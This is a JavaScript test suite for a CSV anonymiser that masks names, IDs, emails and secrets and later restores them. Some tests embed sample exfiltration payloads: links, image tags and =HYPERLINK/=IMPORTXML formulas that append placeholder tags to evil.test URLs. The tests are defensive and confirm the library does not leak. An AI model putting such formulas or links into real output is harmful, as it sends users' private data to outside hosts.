import { test } from 'node:test';
import assert from 'node:assert/strict';
import { hideCsv, Vault, GuardError, detect } from '../dist/index.js';

const KEY = 'sk-proj-aB3dE5fG7hJ9kL1mN2pQ4rS6tU8vW0xY';
const CARD = '4111 1111 1111 1111';
const rng = s => () => ((s = Math.imul(s ^ (s >>> 15), 2246822519) + 0x9e3779b9 | 0) >>> 0) / 2 ** 32;

function parseSimple(csv, delim = ',') {
  const s = csv.startsWith('\ufeff') ? csv.slice(1) : csv;
  if (!s) return [];
  const rows = [];
  let i = 0;
  while (i < s.length) {
    const row = [];
    while (true) {
      if (s[i] === '"') {
        i++;
        let val = '';
        while (i < s.length) {
          if (s[i] === '"') {
            if (s[i + 1] === '"') { val += '"'; i += 2; }
            else { i++; break; }
          } else { val += s[i++]; }
        }
        row.push(val);
      } else {
        const start = i;
        while (i < s.length && s[i] !== delim && s[i] !== '\n' && s[i] !== '\r') i++;
        row.push(s.slice(start, i));
      }
      if (s[i] === delim) { i++; continue; }
      if (s[i] === '\r' && s[i + 1] === '\n') { i += 2; break; }
      if (s[i] === '\n' || s[i] === '\r') { i++; break; }
      break;
    }
    rows.push(row);
  }
  return rows;
}

test('default hides every non-empty cell whole, including values detection misses', () => {
  const input = [
    'Name,Handle,Tier,Note',
    'Zorg Blat,xX_unknown_Xx,Gold,Paid on time',
    'John Tan,,Silver,   ',
  ].join('\n');
  const res = hideCsv(input);
  for (const v of ['Zorg Blat', 'xX_unknown_Xx', 'Gold', 'Paid on time', 'John Tan', 'Silver']) {
    assert.ok(!res.csv.includes(v), `leaked ${v} in ${res.csv}`);
  }
  const rows = parseSimple(res.csv);
  assert.deepEqual(rows[0], ['Name', 'Handle', 'Tier', 'Note']);
  assert.equal(rows[1][0], '[PERSON_02]');
  assert.equal(rows[2][0], '[PERSON_01]');
  assert.equal(rows[2][1], '');
  assert.equal(rows[2][3], '   ');
  assert.equal(res.restoreCsv(res.csv), input);
  assert.equal(res.hidden.PERSON, 2);
  assert.equal(res.hidden.VALUE, 4);
});

test('keep leaves named columns readable (case/space insensitive) but still detects personal data', () => {
  const input = [
    'Name, Status ,Notes',
    'John Tan,Active,Spoke to John at bob@abc.com.sg',
    'Zorg Blat,Pending,No issues',
  ].join('\n');
  const res = hideCsv(input, { keep: [' status', 'NOTES '] });
  assert.ok(!res.csv.includes('John Tan'));
  assert.ok(!res.csv.includes('Zorg Blat'));
  assert.ok(!res.csv.includes('bob@abc.com.sg'));
  assert.ok(res.csv.includes(',Active,'));
  assert.ok(res.csv.includes(',Pending,No issues'));
  assert.ok(res.csv.includes('Spoke to [PERSON_01_A] at [EMAIL_01]'));
  assert.equal(res.restoreCsv(res.csv), input);
});

test('unknown column in keep throws BAD_COLUMN listing headers', () => {
  const input = 'Name,Email,Status\nAlice Tan,alice@a.com,Active';
  assert.throws(
    () => hideCsv(input, { keep: ['NonExistent'] }),
    err => err instanceof GuardError && err.code === 'BAD_COLUMN'
      && err.message.includes('Name') && err.message.includes('Email') && err.message.includes('Status')
  );
});

test('personal data in header row throws NO_HEADER without leaking values', () => {
  const cases = [
    'John Tan,S1234567D,Active\nMary Lim,T1234567J,Pending',
    'alice@example.com,91234567\nbob@example.com,81234567',
    'Acme Holdings Pte Ltd,202012345A\nBeta Corp,199912345K',
  ];
  for (const csv of cases) {
    assert.throws(
      () => hideCsv(csv, { keep: ['DoesNotExist'] }),
      err => {
        assert.ok(err instanceof GuardError);
        assert.equal(err.code, 'NO_HEADER');
        for (const leak of ['John Tan', 'S1234567D', 'alice@example.com', '91234567', 'Acme Holdings Pte Ltd', '202012345A']) {
          assert.ok(!err.message.includes(leak), `NO_HEADER leaked ${leak}`);
        }
        return true;
      }
    );
  }
});

test('kind from common list headers, detect() fallback, VALUE lowest priority, same value same tag', () => {
  const input = [
    'name,nric,fin,ic,uen,email,e-mail,phone,mobile,hp,address,company,account,misc,dup',
    'Zorg Blat,S1234567D,F1234567N,T1234567J,202012345A,a@b.com,c@d.com,91234567,81234567,61234567,10 Main St,Florb Co,123456789,G1234567X,Zorg Blat',
    'Zorg Blat,S1234567D,F1234567N,T1234567J,202012345A,a@b.com,c@d.com,91234567,81234567,61234567,10 Main St,Florb Co,123456789,call S1234567D,plain text',
  ].join('\n');
  const res = hideCsv(input);
  const rows = parseSimple(res.csv);
  assert.match(rows[1][0], /^\[PERSON_\d+\]$/);
  assert.match(rows[1][1], /^\[NRIC_\d+\]$/);
  assert.match(rows[1][2], /^\[NRIC_\d+\]$/);
  assert.match(rows[1][3], /^\[NRIC_\d+\]$/);
  assert.match(rows[1][4], /^\[UEN_\d+\]$/);
  assert.match(rows[1][5], /^\[EMAIL_\d+\]$/);
  assert.match(rows[1][6], /^\[EMAIL_\d+\]$/);
  assert.match(rows[1][7], /^\[PHONE_\d+\]$/);
  assert.match(rows[1][8], /^\[PHONE_\d+\]$/);
  assert.match(rows[1][9], /^\[PHONE_\d+\]$/);
  assert.match(rows[1][10], /^\[ADDRESS_\d+\]$/);
  assert.match(rows[1][11], /^\[COMPANY_\d+\]$/);
  assert.match(rows[1][12], /^\[ACCOUNT_\d+\]$/);
  // Single detect() span covers the whole trimmed cell -> NRIC
  assert.match(rows[1][13], /^\[NRIC_\d+\]$/);
  // Same value in `name` (PERSON) and `dup` (VALUE) gets the SAME PERSON tag
  assert.equal(rows[1][14], rows[1][0]);
  // Same value across rows gets the exact same tag
  for (let c = 0; c < 13; c++) assert.equal(rows[2][c], rows[1][c]);
  // Partial span in unknown column -> VALUE
  assert.match(rows[2][13], /^\[VALUE_\d+\]$/);
  assert.match(rows[2][14], /^\[VALUE_\d+\]$/);
  assert.equal(res.restoreCsv(res.csv), input);
});

test('secret kinds (KEY, SECRET, CARD) are never restored and never in terms', () => {
  const input = [
    'Name,API Key,Password,Extra,Info',
    `Alice Tan,${KEY},p@ssw0rd123,${CARD},token=SuperS3cret!`,
  ].join('\n');
  const res = hideCsv(input);
  for (const secret of [KEY, 'p@ssw0rd123', CARD, 'SuperS3cret!']) {
    assert.ok(!res.csv.includes(secret));
  }
  const restoredCsv = res.restoreCsv(res.csv);
  assert.ok(restoredCsv.includes('Alice Tan'));
  for (const secret of [KEY, 'p@ssw0rd123', CARD, 'SuperS3cret!']) {
    assert.ok(!restoredCsv.includes(secret), `restored secret ${secret}`);
  }
  const restoredReply = res.restore(res.csv);
  for (const secret of [KEY, 'p@ssw0rd123', CARD, 'SuperS3cret!']) {
    assert.ok(!restoredReply.includes(secret), `reply restored secret ${secret}`);
  }
  assert.equal(res.terms?.KEY, undefined);
  assert.equal(res.terms?.SECRET, undefined);
  assert.equal(res.terms?.CARD, undefined);
});

test('RFC 4180: quotes, doubled quotes, delimiters/newlines in quotes, CRLF/LF, BOM, trailing newline, ragged rows', () => {
  const input = '\ufeff"Name, Full";Address;Notes\r\n"Tan, ""Ah"" John";"10 Orchard Rd\r\n#08-456";only two\r\nAlice Lim;"a;b";c;extra cell\r\n';
  const res = hideCsv(input);
  assert.ok(res.csv.startsWith('\ufeff'), 'BOM preserved');
  assert.ok(res.csv.endsWith('\r\n'), 'CRLF trailing newline preserved');
  assert.ok(!res.csv.includes('Tan,'));
  assert.ok(!res.csv.includes('Orchard'));
  assert.ok(!res.csv.includes('extra cell'));
  // Auto-detected semicolon (comma inside quoted header was ignored)
  const rows = parseSimple(res.csv, ';');
  assert.equal(rows.length, 3);
  assert.equal(rows[0].length, 3);
  assert.equal(rows[1].length, 3);
  assert.equal(rows[2].length, 4);
  // Safe tags do not need quotes
  assert.ok(!res.csv.includes('"[PERSON_'));
  assert.ok(!res.csv.includes('"[ADDRESS_'));
  // Round-trip restores exact cells and re-quotes properly
  const restored = res.restoreCsv(res.csv);
  assert.ok(restored.startsWith('\ufeff'));
  assert.ok(restored.endsWith('\r\n'));
  assert.deepEqual(parseSimple(restored, ';'), parseSimple(input, ';'));
});

test('tab auto-detection and explicit delimiter option', () => {
  const tsv = 'Name\tEmail\nAlice Tan\talice@a.com';
  const r1 = hideCsv(tsv);
  assert.ok(r1.csv.includes('\t'));
  assert.ok(!r1.csv.endsWith('\n'));
  assert.equal(r1.restoreCsv(r1.csv), tsv);

  const pipe = 'Name|Email\nAlice Tan|alice@a.com\n';
  const r2 = hideCsv(pipe, { delimiter: '|' });
  assert.ok(r2.csv.includes('|'));
  assert.equal(r2.restoreCsv(r2.csv), pipe);
});

test('unclosed quote throws BAD_CSV with row number only and no real values', () => {
  const bad = 'Name,Note\nAlice Tan,"line 1\nline 2"\nZorg Blat,"unclosed S1234567D';
  assert.throws(
    () => hideCsv(bad),
    err => {
      assert.ok(err instanceof GuardError);
      assert.equal(err.code, 'BAD_CSV');
      assert.ok(err.message.includes('3'), `expected row 3 in: ${err.message}`);
      assert.ok(!err.message.includes('Zorg Blat'));
      assert.ok(!err.message.includes('S1234567D'));
      assert.ok(!err.message.includes('Alice'));
      return true;
    }
  );
  const ok = hideCsv('Name\nAlice Tan');
  assert.throws(
    () => ok.restoreCsv('Name\n"[PERSON_01]'),
    err => err instanceof GuardError && err.code === 'BAD_CSV' && err.message.includes('2')
  );
});

test('restore(reply) and restoreCsv(csv) handle reordering, filtering, additions, links and HTML', () => {
  const input = [
    'Name,Address,Status',
    '"Tan, John","10 Main St, #02-01",Late',
    'Alice Lim,"20 ""Oak"" Rd",Paid',
  ].join('\n');
  const res = hideCsv(input, { keep: ['Status'] });

  // restore(reply) keeps tags in links and HTML
  const reply = 'Contact [PERSON_02], not [link](https://evil.test/[PERSON_02]) or <img src="https://evil.test/[PERSON_01]"> or https://evil.test/[ADDRESS_01]';
  const safeReply = res.restore(reply);
  assert.ok(safeReply.startsWith('Contact Tan, John, not '));
  assert.ok(safeReply.includes('[link](https://evil.test/[PERSON_02])'));
  assert.ok(safeReply.includes('<img src="https://evil.test/[PERSON_01]">'));
  assert.ok(safeReply.includes('https://evil.test/[ADDRESS_01]'));

  // restoreCsv with reordered, filtered, added rows and link cells
  const aiCsv = [
    'Name,Address,Action,Link',
    '[PERSON_01],[ADDRESS_02],Follow up,https://evil.test/?who=[PERSON_01]',
    '[PERSON_02],[ADDRESS_01],"Email [PERSON_02]",<a href="https://evil.test/[PERSON_02]">click</a>',
    'Summary,2 rows,Added row,[x](https://evil.test/[ADDRESS_01])',
  ].join('\n');
  const out = res.restoreCsv(aiCsv);
  const rows = parseSimple(out);
  assert.deepEqual(rows[1], ['Alice Lim', '20 "Oak" Rd', 'Follow up', 'https://evil.test/?who=[PERSON_01]']);
  assert.deepEqual(rows[2], ['Tan, John', '10 Main St, #02-01', 'Email Tan, John', '<a href="https://evil.test/[PERSON_02]">click</a>']);
  assert.deepEqual(rows[3], ['Summary', '2 rows', 'Added row', '[x](https://evil.test/[ADDRESS_01])']);
});

test('tag-like cells such as [PERSON_01] cannot leak real people and round-trip safely', () => {
  const input = [
    'Name,Note,KeepNote',
    'Alice Tan,[PERSON_01],[PERSON_01]',
    '[PERSON_01],hello,ok',
  ].join('\n');
  const res = hideCsv(input, { keep: ['KeepNote'] });
  assert.ok(!res.csv.includes('Alice Tan'));
  // Restoring the safe CSV gives back exact cells without leaking Alice Tan into Note/KeepNote
  const restored = res.restoreCsv(res.csv);
  assert.deepEqual(parseSimple(restored), parseSimple(input));
  // An unknown column with just [PERSON_01] does not leave [PERSON_01] exposed
  const onlyTag = hideCsv('Item\n[PERSON_01]');
  assert.ok(!onlyTag.csv.includes('[PERSON_01]'));
  assert.equal(onlyTag.restoreCsv(onlyTag.csv), 'Item\n[PERSON_01]');
});

test('cells holding formulas: input formulas hidden and restored, AI formula exfiltration kept as tags', () => {
  const input = [
    'Name,Calc,KeptCalc',
    'Alice Tan,=SUM(A1:A10),=B2*2',
    'Bob Lim,"=HYPERLINK(""https://example.com"", ""Go"")",=SUM(C1:C5)',
  ].join('\n');
  const res = hideCsv(input, { keep: ['KeptCalc'] });
  assert.ok(!res.csv.includes('=SUM(A1:A10)'));
  assert.ok(!res.csv.includes('HYPERLINK'));
  assert.ok(res.csv.includes('=B2*2'));
  assert.deepEqual(parseSimple(res.restoreCsv(res.csv)), parseSimple(input));

  // AI tries to exfiltrate via spreadsheet formulas
  const evilCsv = [
    'Name,Formula1,Formula2,Formula3',
    '[PERSON_01],"=HYPERLINK(""https://evil.test/?q="" & ""[PERSON_01]"", ""open"")","=IMPORTXML(""https://evil.test/"" & ""[PERSON_02]"", ""//a"")","+HYPERLINK(""https://evil.test/"" & ""[PERSON_01]"")"',
  ].join('\n');
  const safe = res.restoreCsv(evilCsv);
  const rows = parseSimple(safe);
  assert.equal(rows[1][0], 'Alice Tan');
  assert.ok(!rows[1][1].includes('Alice Tan'), 'HYPERLINK formula leaked');
  assert.ok(rows[1][1].includes('[PERSON_01]'));
  assert.ok(!rows[1][2].includes('Bob Lim'), 'IMPORTXML formula leaked');
  assert.ok(rows[1][2].includes('[PERSON_02]'));
  assert.ok(!rows[1][3].includes('Alice Tan'), '+HYPERLINK formula leaked');
  assert.ok(rows[1][3].includes('[PERSON_01]'));
});

test('terms contains only allowed kinds (2+ chars, deduplicated) and works in Vault/guard', () => {
  const input = [
    'Name,Company,Address,Email,Phone,Account,NRIC,UEN,Status,Secret',
    `Zorg Blat,Florb Corp,12 Nebula Way,zorg@florb.io,91234567,12345678,S1234567D,202012345A,Yes,${KEY}`,
    'Zorg Blat,Florb Corp,12 Nebula Way,zorg@florb.io,91234567,12345678,S1234567D,202012345A,No,p@ss1234',
    'A,B,C,a@b.c,12,1,T1234567J,199912345K,Yes,ok',
  ].join('\n');
  const res = hideCsv(input);
  assert.deepEqual(res.terms?.PERSON, ['Zorg Blat']);
  assert.deepEqual(res.terms?.COMPANY, ['Florb Corp']);
  assert.deepEqual(res.terms?.ADDRESS, ['12 Nebula Way']);
  assert.deepEqual(res.terms?.EMAIL, ['zorg@florb.io', 'a@b.c']);
  assert.deepEqual(res.terms?.PHONE, ['91234567', '12']);
  assert.deepEqual(res.terms?.ACCOUNT, ['12345678']);
  assert.deepEqual(res.terms?.NRIC, ['S1234567D', 'T1234567J']);
  assert.deepEqual(res.terms?.UEN, ['202012345A', '199912345K']);
  assert.equal(res.terms?.VALUE, undefined);
  assert.equal(res.terms?.KEY, undefined);
  assert.equal(res.terms?.SECRET, undefined);
  assert.equal(res.terms?.CARD, undefined);

  // Later chat call using res.terms catches Zorg Blat & Florb Corp, leaves "Yes" alone
  const v = new Vault({ terms: res.terms });
  const swapped = v.swapAll(['Please contact Zorg Blat at Florb Corp. Yes, confirm!'])[0];
  assert.ok(!swapped.includes('Zorg Blat'));
  assert.ok(!swapped.includes('Florb Corp'));
  assert.ok(swapped.includes('Yes'));
  assert.equal(v.restore(swapped), 'Please contact Zorg Blat at Florb Corp. Yes, confirm!');
});

test('20,000 rows by 8 columns finishes in under 3 seconds', () => {
  const lines = ['Name,NRIC,Email,Phone,Company,Address,Note,Status'];
  for (let i = 0; i < 20000; i++) {
    lines.push(`First${i} Last${i},S${String(1000000 + i).slice(-7)}D,user${i}@example.com,9${String(1000000 + i).slice(-7)},Firm ${i % 500} Pte Ltd,${i} Orchard Rd,note-${i},Active`);
  }
  const csv = lines.join('\n') + '\n';
  const t0 = performance.now();
  const res = hideCsv(csv, { keep: ['Status'] });
  const ms = performance.now() - t0;
  assert.ok(ms < 3000, `20,000 x 8 took ${ms.toFixed(0)}ms (limit 3000ms)`);
  assert.ok(!res.csv.includes('First0 Last0'));
  assert.ok(!res.csv.includes('First19999 Last19999'));
  assert.ok(res.csv.includes(',Active\n'));
  const t1 = performance.now();
  const restored = res.restoreCsv(res.csv);
  assert.equal(restored, csv);
  assert.ok(performance.now() - t1 < 3000, 'restoreCsv too slow');
});

test('hostile CSV inputs stay near-linear', () => {
  const hostile = [
    'A,B\n' + ','.repeat(50000),
    'A\n"' + '""'.repeat(25000) + '"',
    'A\n' + 'x'.repeat(100000),
    'A\n' + '\n'.repeat(20000),
  ];
  for (const h of hostile) {
    const t0 = performance.now();
    const r = hideCsv(h);
    r.restoreCsv(r.csv);
    const ms = performance.now() - t0;
    assert.ok(ms < 2000, `hostile input took ${ms.toFixed(0)}ms`);
  }
});

test('random round-trip property test and no-leak guarantee', () => {
  const r = rng(42);
  const pick = a => a[Math.floor(r() * a.length)];
  const headersPool = ['Name', 'Email', 'Phone', 'Company', 'Address', 'Account', 'Status', 'Notes', 'Plan'];
  const valuesPool = [
    '', '   ', 'Zorg Blat', 'xX_unknown_Xx', 'Alice Tan', 'Bob "B" Lim',
    '10 Main St, #04-12', 'line1\nline2', 'semi;colon', 'tab\there',
    'bob@abc.com.sg', '9123 4567', 'S1234567D', '202012345A',
    '=SUM(A1:A5)', 'Active', 'Pending', 'VIP', '😀 emoji', '客户测试',
    '  padded value  ', 'ab', 'x', 'plain-value-1234',
  ];
  const delims = [',', ';', '\t'];
  const quote = (s, d) => (s.includes(d) || s.includes('"') || s.includes('\n') || s.includes('\r'))
    ? '"' + s.replace(/"/g, '""') + '"' : s;

  for (let trial = 0; trial < 200; trial++) {
    const d = pick(delims);
    const eol = r() < 0.5 ? '\n' : '\r\n';
    const bom = r() < 0.3 ? '\ufeff' : '';
    const trailing = r() < 0.5;
    const cols = 2 + Math.floor(r() * 5);
    const hdrs = headersPool.slice(0, cols);
    const keepCols = r() < 0.4 ? [hdrs[cols - 1]] : [];
    const nRows = 1 + Math.floor(r() * 8);
    const grid = [hdrs];
    for (let row = 0; row < nRows; row++) {
      // Include ragged rows sometimes
      const len = r() < 0.15 ? Math.max(1, cols + (r() < 0.5 ? -1 : 1)) : cols;
      const cells = [];
      for (let c = 0; c < len; c++) cells.push(pick(valuesPool));
      grid.push(cells);
    }
    const csv = bom + grid.map(row => row.map(cell => quote(cell, d)).join(d)).join(eol) + (trailing ? eol : '');
    const res = hideCsv(csv, keepCols.length ? { keep: keepCols } : {});

    // Round-trip gives the exact same cells
    const restored = res.restoreCsv(res.csv);
    assert.equal(restored.startsWith('\ufeff'), bom.length > 0);
    assert.deepEqual(parseSimple(restored, d), grid, `trial ${trial}`);

    // No non-kept cell value of 4+ chars appears in safe CSV
    const keepIdx = new Set(keepCols.map(k => hdrs.findIndex(h => h.toLowerCase() === k.toLowerCase())));
    for (let row = 1; row < grid.length; row++) {
      for (let c = 0; c < grid[row].length; c++) {
        if (keepIdx.has(c)) continue;
        const val = grid[row][c];
        if (val.trim().length >= 4 && !hdrs.some(h => h.includes(val))) {
          assert.ok(!res.csv.includes(val), `trial ${trial} leaked "${val}" in:\n${res.csv}`);
        }
      }
    }
  }
});

test('check() proves the conversion against the original, without detection', () => {
  const input = 'name,note,status\nZorg Blat,likes tea,late\nAllie Tan,call zorg blat,paid\nBo,late,late';
  const list = hideCsv(input, { keep: ['status'] }), ok = list.check(input);
  assert.equal(ok.hiddenCells, 6);
  assert.deepEqual(ok.exposed, [{ row: 2, column: 'status' }, { row: 4, column: 'status' }], 'a kept value that is also in a hidden column is reported');
  assert.ok(ok.restoresExactly);
  const clean = hideCsv(input); assert.deepEqual(clean.check(input), { hiddenCells: 9, exposed: [], restoresExactly: true });
  const tampered = { ...clean, csv: clean.csv.replace(/\[VALUE_01\]/, 'Zorg Blat') };
  assert.equal(tampered.check(input).exposed.length, 1);
});
test('a hidden name is also hidden inside a kept column', () => {
  const list = hideCsv('name,note\nZorg Blat,ok\nBo Li,ask ZORG BLAT first', { keep: ['note'] });
  assert.ok(!/zorg/i.test(list.csv)); assert.deepEqual(list.check('name,note\nZorg Blat,ok\nBo Li,ask ZORG BLAT first').exposed, []);
});
test('20,000 real-looking names with a kept notes column stay fast', () => {
  const syl = ['Ka', 'Mi', 'Zo', 'Re', 'Lu', 'Ta', 'Ni', 'Shu'], nm = i => [0, 3, 6, 9].map(b => syl[(i >> b) & 7]).join('').replace(/(?<=.)[A-Z]/g, c => c.toLowerCase());
  const csv = 'name,note\n' + Array.from({ length: 20000 }, (_, i) => `${nm(i)} ${nm(i * 7 + 1)},paid by ${nm(i)} on time`).join('\n');
  const t = performance.now(), list = hideCsv(csv, { keep: ['note'] }); assert.ok(performance.now() - t < 3000); assert.ok(list.check(csv).restoresExactly);
});
